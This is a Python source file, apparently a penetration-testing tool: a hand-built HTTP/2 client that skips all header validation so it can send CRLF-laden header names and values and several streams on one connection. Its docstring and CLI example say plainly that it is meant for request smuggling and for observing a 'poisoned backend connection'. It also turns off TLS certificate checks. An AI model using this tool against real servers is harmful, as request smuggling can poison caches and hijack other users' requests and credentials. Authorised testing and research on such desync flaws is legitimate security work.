#!/usr/bin/env python3
"""Raw HTTP/2 client with zero header validation.

hyper-h2 refuses connection-specific headers (transfer-encoding) and does its
own normalisation, so smuggling work needs hand-built frames + a direct HPACK
encoder. This module gives byte-exact control over header names/values,
including embedded CRLF, and can replay several streams on ONE connection so a
poisoned backend connection can be observed.

CLI:
  py tools/h2raw.py --host HOST [--proxy 127.0.0.1:7890] \
      --header 'GET / HTTP/1.1\r\nHost: HOST\r\n\r\nx' --method GET --path /
"""
from __future__ import annotations

import argparse
import socket
import ssl
import struct
import sys
import time

import hpack

PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

DATA = 0
HEADERS = 1
PRIORITY = 2
RST_STREAM = 3
SETTINGS = 4
PUSH_PROMISE = 5
PING = 6
GOAWAY = 7
WINDOW_UPDATE = 8
CONTINUATION = 9

FLAG_END_STREAM = 0x1
FLAG_ACK = 0x1
FLAG_END_HEADERS = 0x4

MAX_FRAME = 16384


def esc(s: str) -> bytes:
    """Turn CLI text into raw bytes, honouring \\r \\n \\t \\xNN."""
    out = bytearray()
    i = 0
    while i < len(s):
        ch = s[i]
        if ch == "\\" and i + 1 < len(s):
            nxt = s[i + 1]
            if nxt == "r":
                out.append(0x0D); i += 2; continue
            if nxt == "n":
                out.append(0x0A); i += 2; continue
            if nxt == "t":
                out.append(0x09); i += 2; continue
            if nxt == "\\":
                out.append(0x5C); i += 2; continue
            if nxt == "x" and i + 3 < len(s):
                out.append(int(s[i + 2:i + 4], 16)); i += 4; continue
        out.extend(ch.encode("latin-1", "replace"))
        i += 1
    return bytes(out)


def frame(ftype: int, flags: int, sid: int, payload: bytes = b"") -> bytes:
    return (struct.pack(">I", len(payload))[1:]
            + bytes((ftype, flags))
            + struct.pack(">I", sid & 0x7FFFFFFF)
            + payload)


def open_tls(host: str, port: int = 443, proxy: str | None = None,
             timeout: float = 15.0) -> ssl.SSLSocket:
    if proxy:
        ph, _, pp = proxy.replace("http://", "").partition(":")
        sock = socket.create_connection((ph, int(pp or 8080)), timeout=timeout)
        sock.sendall(f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n".encode())
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = sock.recv(4096)
            if not chunk:
                raise RuntimeError("proxy closed during CONNECT")
            buf += chunk
        line = buf.split(b"\r\n", 1)[0]
        if b" 200" not in line:
            raise RuntimeError(f"CONNECT refused: {line!r}")
        rest = buf.split(b"\r\n\r\n", 1)[1]
        if rest:
            sock = _Prefixed(sock, rest)
    else:
        sock = socket.create_connection((host, port), timeout=timeout)

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    tls = ctx.wrap_socket(sock, server_hostname=host)
    if tls.selected_alpn_protocol() != "h2":
        raise RuntimeError(f"ALPN is {tls.selected_alpn_protocol()!r}, not h2")
    return tls


class _Prefixed:
    """Socket wrapper that replays bytes already read past the CONNECT header."""

    def __init__(self, sock, head: bytes):
        self._sock = sock
        self._head = head

    def recv(self, n, *a):
        if self._head:
            out, self._head = self._head[:n], self._head[n:]
            return out
        return self._sock.recv(n, *a)

    def sendall(self, b, *a):
        return self._sock.sendall(b, *a)

    def setsockopt(self, *a):
        return self._sock.setsockopt(*a)

    def close(self):
        return self._sock.close()

    def fileno(self):
        return self._sock.fileno()


class H2:
    def __init__(self, host: str, port: int = 443, proxy: str | None = None,
                 timeout: float = 15.0):
        self.host = host
        self.tls = open_tls(host, port, proxy, timeout)
        self.buf = b""
        self.enc = hpack.Encoder()
        self.dec = hpack.Decoder()
        self.resp: dict[int, dict] = {}
        self.goaway: bytes | None = None
        self.settings: list[tuple[int, int]] = []
        self.sock_errors: list[str] = []
        self.tls.sendall(PREFACE)
        self._send_frame(SETTINGS, 0, 0, b"")

    # ---- low level -------------------------------------------------
    def _send_frame(self, ftype: int, flags: int, sid: int, payload: bytes = b""):
        self.tls.sendall(frame(ftype, flags, sid, payload))

    def _recv(self, n: int, deadline: float) -> bytes:
        while len(self.buf) < n:
            remain = deadline - time.time()
            if remain <= 0:
                raise TimeoutError
            self.tls.settimeout(remain)
            chunk = self.tls.recv(65535)
            if not chunk:
                raise ConnectionError("peer closed")
            self.buf += chunk
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def _read_frame(self, deadline: float):
        head = self._recv(9, deadline)
        length = int.from_bytes(head[0:3], "big")
        ftype, flags = head[3], head[4]
        sid = int.from_bytes(head[5:9], "big") & 0x7FFFFFFF
        payload = self._recv(length, deadline) if length else b""
        return ftype, flags, sid, payload

    # ---- request side ----------------------------------------------
    def send(self, sid: int, headers: list[tuple[bytes, bytes]],
             body: bytes = b"", end_stream: bool = True):
        block = self.enc.encode(headers)
        chunks = [block[i:i + MAX_FRAME] for i in range(0, len(block), MAX_FRAME)] or [b""]
        self.resp.setdefault(sid, {"headers": [], "body": bytearray(),
                                   "status": None, "ended": False, "rst": None})
        first_flags = FLAG_END_HEADERS if len(chunks) == 1 else 0
        if end_stream and not body:
            first_flags |= FLAG_END_STREAM
        self._send_frame(HEADERS, first_flags, sid, chunks[0])
        for c in chunks[1:]:
            self._send_frame(CONTINUATION, FLAG_END_HEADERS, sid, c)
        if body:
            pos = 0
            while pos < len(body):
                part = body[pos:pos + MAX_FRAME]
                pos += len(part)
                flags = FLAG_END_STREAM if (end_stream and pos >= len(body)) else 0
                self._send_frame(DATA, flags, sid, part)
        elif end_stream and not body and not (first_flags & FLAG_END_STREAM):
            self._send_frame(DATA, FLAG_END_STREAM, sid, b"")

    # ---- response side ---------------------------------------------
    def pump(self, seconds: float = 6.0, until_streams: set[int] | None = None) -> dict:
        deadline = time.time() + seconds
        pending_hdr: dict[int, list[bytes]] = {}
        while time.time() < deadline:
            if until_streams and all(self.resp.get(s, {}).get("ended") or
                                     self.resp.get(s, {}).get("rst") is not None
                                     for s in until_streams):
                break
            try:
                ftype, flags, sid, payload = self._read_frame(deadline)
            except TimeoutError:
                break
            except (ConnectionError, OSError) as exc:
                self.sock_errors.append(str(exc))
                break

            if ftype == SETTINGS:
                if not flags & FLAG_ACK:
                    for i in range(0, len(payload) - 5, 6):
                        ident = int.from_bytes(payload[i:i + 2], "big")
                        val = int.from_bytes(payload[i + 2:i + 6], "big")
                        self.settings.append((ident, val))
                    self._send_frame(SETTINGS, FLAG_ACK, 0, b"")
            elif ftype == PING and not flags & FLAG_ACK:
                self._send_frame(PING, FLAG_ACK, 0, payload)
            elif ftype == GOAWAY:
                self.goaway = payload
                break
            elif ftype in (HEADERS, CONTINUATION):
                slot = self.resp.setdefault(sid, {"headers": [], "body": bytearray(),
                                                  "status": None, "ended": False,
                                                  "rst": None})
                hdrbuf = pending_hdr.setdefault(sid, [])
                hdrbuf.append(payload)
                if ftype == HEADERS and flags & 0x8:  # padded
                    pad = payload[0]
                    hdrbuf[-1] = payload[1:len(payload) - pad]
                if flags & FLAG_END_HEADERS:
                    block = b"".join(hdrbuf)
                    pending_hdr[sid] = []
                    try:
                        decoded = self.dec.decode(block, raw=True)
                    except Exception as exc:  # noqa: BLE001
                        slot["headers"].append((b"<decode-error>", str(exc).encode()))
                        decoded = []
                    for name, value in decoded:
                        slot["headers"].append((name, value))
                        if name == b":status":
                            slot["status"] = value.decode()
                if flags & FLAG_END_STREAM:
                    slot["ended"] = True
            elif ftype == DATA:
                slot = self.resp.setdefault(sid, {"headers": [], "body": bytearray(),
                                                 "status": None, "ended": False,
                                                 "rst": None})
                data = payload
                if flags & 0x8:
                    data = payload[1:len(payload) - payload[0]]
                slot["body"] += data
                if data:
                    self._send_frame(WINDOW_UPDATE, 0, 0, struct.pack(">I", len(data)))
                    self._send_frame(WINDOW_UPDATE, 0, sid, struct.pack(">I", len(data)))
                if flags & FLAG_END_STREAM:
                    slot["ended"] = True
            elif ftype == RST_STREAM:
                slot = self.resp.setdefault(sid, {"headers": [], "body": bytearray(),
                                                 "status": None, "ended": False,
                                                 "rst": None})
                slot["rst"] = int.from_bytes(payload[:4], "big")
                slot["ended"] = True
        return self.resp

    def close(self):
        try:
            self.tls.close()
        except OSError:
            pass


def hdrs(method: str, path: str, authority: str, extra: list[tuple[bytes, bytes]]):
    base = [(b":method", method.encode()), (b":path", path.encode()),
            (b":scheme", b"https"), (b":authority", authority.encode())]
    return base + extra


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--method", default="GET")
    ap.add_argument("--path", default="/")
    ap.add_argument("--header", action="append", default=[],
                    help="raw 'name: value' header; escapes \\r \\n supported")
    ap.add_argument("--rawname", action="append", default=[],
                    help="entire string is the header NAME (CRLF stays in the name)")
    ap.add_argument("--rawvalue", default="xyz", help="value used with --rawname")
    ap.add_argument("--seq", default="",
                    help='extra streams: "method path" separated by ;;')
    ap.add_argument("--wait", type=float, default=6.0)
    args = ap.parse_args()

    extra = []
    for raw in args.header:
        name, _, value = raw.partition(":")
        extra.append((esc(name), esc(value.lstrip(" "))))
    for raw in args.rawname:
        extra.append((esc(raw), esc(args.rawvalue)))

    c = H2(args.host, args.port, args.proxy)
    c.send(1, hdrs(args.method, args.path, args.host, extra))
    sid = 3
    for item in [s for s in args.seq.split(";;") if s.strip()]:
        m, _, p = item.strip().partition(" ")
        c.send(sid, hdrs(m, p, args.host, []))
        sid += 2
    c.pump(args.wait)
    for s in sorted(c.resp):
        r = c.resp[s]
        body = bytes(r["body"])
        print(f"stream {s}: status={r['status']} rst={r['rst']} bytes={len(body)}")
        for n, v in r["headers"]:
            if n not in (b":status",):
                print(f"   {n.decode('latin-1')}: {v.decode('latin-1')[:120]}")
        print("   body:", body[:300].decode("utf-8", "replace").replace("\n", " ")[:300])
    if c.goaway:
        print("GOAWAY:", c.goaway[:80])
    if c.sock_errors:
        print("sock:", c.sock_errors)
    c.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
